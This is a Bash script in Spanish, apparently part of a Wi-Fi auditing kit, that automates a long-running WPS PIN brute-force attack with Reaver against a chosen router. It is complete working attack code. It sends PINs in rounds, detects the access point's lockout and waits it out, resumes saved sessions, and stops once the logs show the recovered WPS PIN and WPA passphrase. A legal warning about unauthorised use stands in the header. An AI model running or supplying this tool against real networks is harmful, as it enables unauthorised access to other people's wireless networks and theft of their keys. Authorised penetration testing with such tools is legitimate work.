#!/usr/bin/env bash
# =============================================================================
# run_reaver_largo.sh — ataque WPS PIN prolongado con Reaver (kit-auditoria)
# =============================================================================
# AVISO LEGAL: enviar PINs WPS a un router que no es tuyo o que no tienes
# autorización expresa para auditar es ilegal en España (arts. 197 y 264 CP,
# LSSI 34/2002), aunque no aciertes. "Solo era una prueba" no exime.
# El PIN y la PSK que aparezcan quedan en los logs locales: no los subas a
# ningún repositorio.
#
# Estrategia prolongada:
#   - Cada ronda envía --intentos-ronda PINs con retardo --retardo s entre ellos.
#   - Si el AP se BLOQUEA (rate limiting), espera --espera-bloqueo s y vuelve a
#     probar con una sonda de 1 intento; si sigue bloqueado, espera otra vez.
#   - Si la ronda termina sin PIN y sin bloqueo, encadena otra ronda.
#   - Para al encontrar el PIN, al alcanzar --rondas-max, o con Ctrl-C
#     (guarda el progreso: Reaver recuerda el último PIN probado en --session).
#
# Uso: sudo ./run_reaver_largo.sh --interfaz wlan0mon --bssid AA:BB:... --canal N
#      (la interfaz debe estar ya en modo monitor; usa run_wps_scan.sh como guía)
# =============================================================================
set -u

SCRIPT_DIR=$(dirname -- "$(readlink -f -- "${BASH_SOURCE[0]}")")
source "$SCRIPT_DIR/i18n.sh"
i18n_cargar

INTERFAZ=; BSSID=; CANAL=; INTENTOS_RONDA=10; RETARDO=15
ESPERA_BLOQUEO=900; RONDAS_MAX=24; SESION=; SALIDA_DIR=; SECO=0

uso(){ _aux_text=; t _aux_text aux.run_reaver_largo.help '============================================================================={newline}run_reaver_largo.sh — ataque WPS PIN prolongado con Reaver (kit-auditoria){newline}============================================================================={newline}AVISO LEGAL: enviar PINs WPS a un router que no es tuyo o que no tienes{newline}autorización expresa para auditar es ilegal en España (arts. 197 y 264 CP,{newline}LSSI 34/2002), aunque no aciertes. "Solo era una prueba" no exime.{newline}El PIN y la PSK que aparezcan quedan en los logs locales: no los subas a{newline}ningún repositorio.{newline}{newline}Estrategia prolongada:{newline}  - Cada ronda envía --intentos-ronda PINs con retardo --retardo s entre ellos.{newline}  - Si el AP se BLOQUEA (rate limiting), espera --espera-bloqueo s y vuelve a{newline}    probar con una sonda de 1 intento; si sigue bloqueado, espera otra vez.{newline}  - Si la ronda termina sin PIN y sin bloqueo, encadena otra ronda.{newline}  - Para al encontrar el PIN, al alcanzar --rondas-max, o con Ctrl-C{newline}    (guarda el progreso: Reaver recuerda el último PIN probado en --session).{newline}{newline}Uso: sudo ./run_reaver_largo.sh --interfaz wlan0mon --bssid AA:BB:... --canal N{newline}     (la interfaz debe estar ya en modo monitor; usa run_wps_scan.sh como guía){newline}============================================================================={newline}set -u{newline}{newline}INTERFAZ=; BSSID=; CANAL=; INTENTOS_RONDA=10; RETARDO=15' newline $'\n'; printf '%s\n' "$_aux_text"; exit 0; }

while [ $# -gt 0 ]; do
  case "$1" in
    --help|-h) uso;;
    --dry-run) SECO=1; shift;;
    --interfaz|--bssid|--canal|--intentos-ronda|--retardo|--espera-bloqueo|--rondas-max|--sesion|--salida)
      [ $# -ge 2 ] && [[ "${2:-}" != --* ]] || { { _aux_text= ; t _aux_text reaver.args.missing_value 'falta valor para {value}' value "$1"; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
      case "$1" in
        --interfaz) INTERFAZ=$2;; --bssid) BSSID=$2;; --canal) CANAL=$2;;
        --intentos-ronda) INTENTOS_RONDA=$2;; --retardo) RETARDO=$2;;
        --espera-bloqueo) ESPERA_BLOQUEO=$2;; --rondas-max) RONDAS_MAX=$2;;
        --sesion) SESION=$2;; --salida) SALIDA_DIR=$2;;
      esac
      shift 2;;
    *) { _aux_text= ; t _aux_text reaver.args.unknown 'opción desconocida: {value}' value "$1"; echo '[-] '"$_aux_text"''; } >&2; exit 2;;
  esac
done

[[ "$INTERFAZ" =~ ^[A-Za-z0-9_.-]+$ ]] || { { _aux_text= ; t _aux_text reaver.args.interface 'indica --interfaz válida'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
[[ "$BSSID" =~ ^([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}$ ]] || { { _aux_text= ; t _aux_text reaver.args.bssid '--bssid inválido'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
BSSID=${BSSID^^}
for nombre in CANAL INTENTOS_RONDA RETARDO ESPERA_BLOQUEO RONDAS_MAX; do
  valor=${!nombre}
  [[ "$valor" =~ ^[0-9]+$ ]] && [ "${#valor}" -le 5 ] || { { _aux_text= ; t _aux_text reaver.args.integer '{value} debe ser un entero' value "$nombre"; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
  printf -v "$nombre" '%d' "$((10#$valor))"
done
[ "$CANAL" -ge 1 ] && [ "$CANAL" -le 233 ] || { { _aux_text= ; t _aux_text reaver.args.channel 'canal fuera de 1..233'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
[ "$INTENTOS_RONDA" -ge 1 ] && [ "$INTENTOS_RONDA" -le 200 ] || { { _aux_text= ; t _aux_text reaver.args.attempts '--intentos-ronda fuera de 1..200'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
[ "$RETARDO" -ge 1 ] && [ "$RETARDO" -le 300 ] || { { _aux_text= ; t _aux_text reaver.args.delay '--retardo fuera de 1..300 s'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
[ "$ESPERA_BLOQUEO" -ge 60 ] && [ "$ESPERA_BLOQUEO" -le 7200 ] || { { _aux_text= ; t _aux_text reaver.args.lock_wait '--espera-bloqueo fuera de 60..7200 s'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }
[ "$RONDAS_MAX" -ge 1 ] && [ "$RONDAS_MAX" -le 500 ] || { { _aux_text= ; t _aux_text reaver.args.rounds '--rondas-max fuera de 1..500'; echo '[-] '"$_aux_text"''; } >&2; exit 2; }

buscar_bin(){
  local n=$1 c
  c=$(command -v "$n" 2>/dev/null) && { printf '%s' "$c"; return 0; }
  if [ -n "${SUDO_USER:-}" ] && [ "$SUDO_USER" != root ]; then
    c=$(getent passwd "$SUDO_USER" | cut -d: -f6)
    [ -x "$c/.local/bin/$n" ] && { printf '%s' "$c/.local/bin/$n"; return 0; }
  fi
  return 1
}

if [ "$SECO" -eq 1 ]; then
  { _aux_text= ; t _aux_text reaver.plan.heading 'Reaver prolongado contra {value} canal {detail} por {extra}' value "$BSSID" detail "$CANAL" extra "$INTERFAZ"; echo 'Plan: '"$_aux_text"''; }
  { _aux_text= ; t _aux_text reaver.plan.limits 'rondas de {value} PINs · retardo {detail}s · espera si bloqueo {extra}s · máximo {context} rondas' value "$INTENTOS_RONDA" detail "${RETARDO}" extra "${ESPERA_BLOQUEO}" context "$RONDAS_MAX"; echo '  '"$_aux_text"''; }
  _aux_default_session=
  t _aux_default_session reaver.plan.default_session 'automática en el directorio de salida'
  { _aux_text= ; t _aux_text reaver.plan.session 'sesión de progreso: {value}; PIN y PSK quedan en los logs' value "${SESION:-$_aux_default_session}"; echo '  '"$_aux_text"''; }
  exit 0
fi

[[ $EUID -eq 0 ]] || { { _aux_text= ; t _aux_text reaver.check.root 'ejecuta con sudo'; echo '[-] '"$_aux_text"''; } >&2; exit 1; }
REAVER=$(buscar_bin reaver) || { { _aux_text= ; t _aux_text reaver.check.missing 'falta reaver (o añade ~/.local/bin al PATH)'; echo '[-] '"$_aux_text"''; } >&2; exit 1; }
ip link show "$INTERFAZ" >/dev/null 2>&1 || { { _aux_text= ; t _aux_text reaver.check.interface 'no existe {value}; ponla antes en modo monitor' value "$INTERFAZ"; echo '[-] '"$_aux_text"''; } >&2; exit 1; }

usuario=${SUDO_USER:-${USER:-root}}
if [ -z "$SALIDA_DIR" ]; then
  casa=$(getent passwd "$usuario" | cut -d: -f6)
  SALIDA_DIR="$casa/capturas_wifi/reaver_${BSSID//[:]/_}"
fi
mkdir -p "$SALIDA_DIR" && chmod 700 "$SALIDA_DIR"
# bajo sudo, ceder la propiedad al usuario que lo invocó
if [ -n "${SUDO_UID:-}" ] && [ -n "${SUDO_GID:-}" ]; then
  chown "$SUDO_UID:$SUDO_GID" "$SALIDA_DIR"
fi
# reaver guarda el progreso como <BSSID>.wps en su directorio de trabajo
SESION_DEFAULT="$SALIDA_DIR/${BSSID}.wps"
[ -n "$SESION" ] || SESION="$SESION_DEFAULT"
INT=0
trap 'INT=1' INT

analizar(){ # $1=log -> imprime ENCONTRADO|BLOQUEADO|INCONCLUYENTE
  local log=$1
  if grep -qiE 'WPS PIN: *[0-9]{8}' "$log" && grep -qiE 'WPA PSK: ' "$log"; then
    echo ENCONTRADO
  elif grep -qiE 'locked|rate.?limiting' "$log"; then
    echo BLOQUEADO
  else
    echo INCONCLUYENTE
  fi
}

{ _aux_text= ; t _aux_text reaver.run.heading 'ataque prolongado a {value} (canal {detail}) por {extra}' value "$BSSID" detail "$CANAL" extra "$INTERFAZ"; echo '[i] '"$_aux_text"''; }
{ _aux_text= ; t _aux_text reaver.run.limits 'rondas de {value} · retardo {detail}s · espera-bloqueo {extra}s · máx {context} rondas' value "$INTENTOS_RONDA" detail "${RETARDO}" extra "${ESPERA_BLOQUEO}" context "$RONDAS_MAX"; echo '[i] '"$_aux_text"''; }
{ _aux_text=; t _aux_text reaver.run.logs 'logs (privados, 0700): {path}' path "$SALIDA_DIR"; echo '[i] '"$_aux_text"; }

ronda=1
while [ "$ronda" -le "$RONDAS_MAX" ]; do
  [ "$INT" -eq 1 ] && { { _aux_text= ; t _aux_text reaver.run.interrupted 'interrumpido; el progreso queda en la sesión'; echo '[i] '"$_aux_text"''; }; exit 130; }
  log="$SALIDA_DIR/ronda_$(printf '%03d' "$ronda").log"
  { _aux_text=; t _aux_text reaver.run.round 'ronda {round}/{max} → {path}' round "$ronda" max "$RONDAS_MAX" path "$log"; echo '[i] '"$_aux_text"; }
  orden=("$REAVER" -i "$INTERFAZ" -b "$BSSID" -c "$CANAL" -g "$INTENTOS_RONDA" \
         -d "$RETARDO" -l 120)
  # reaver reanuda con -s <BSSID>.wps; sin sesión previa, la creará en el cwd
  [ -f "$SESION" ] && orden+=(-s "$SESION")
  [ "$CANAL" -gt 14 ] && orden+=(-5)
  timeout $(( INTENTOS_RONDA * (RETARDO + 120) + 300 )) bash -c \
    'cd "$1" && shift && "$@"' _ "$SALIDA_DIR" "${orden[@]}" >"$log" 2>&1
  # el progreso queda en SALIDA_DIR/<BSSID>.wps porque ejecutamos con ese cwd
  estado=$(analizar "$log")
  case "$estado" in
    ENCONTRADO)
      { _aux_text= ; t _aux_text reaver.run.found 'PIN y PSK registrados en {value} (valores privados; no los compartas)' value "$log"; echo '[+] '"$_aux_text"''; }
      exit 0;;
    BLOQUEADO)
      { _aux_text= ; t _aux_text reaver.run.locked 'AP bloqueado; esperando {value}s antes de reintentar' value "${ESPERA_BLOQUEO}"; echo '[!] '"$_aux_text"''; }
      # espera fraccionada para responder a Ctrl-C
      restante=$ESPERA_BLOQUEO
      while [ "$restante" -gt 0 ] && [ "$INT" -eq 0 ]; do
        sleep 10; restante=$((restante - 10))
      done
      ;;
    INCONCLUYENTE)
      { _aux_text= ; t _aux_text reaver.run.inconclusive 'ronda sin PIN y sin bloqueo; encadenando siguiente ronda'; echo '[!] '"$_aux_text"''; }
      ;;
  esac
  ronda=$((ronda + 1))
done
{ _aux_text= ; t _aux_text reaver.run.finished 'sin PIN tras {value} rondas; revisa {detail} y reanuda con --sesion {extra}' value "$RONDAS_MAX" detail "$SALIDA_DIR" extra "$SESION"; echo '[-] '"$_aux_text"''; }
exit 1
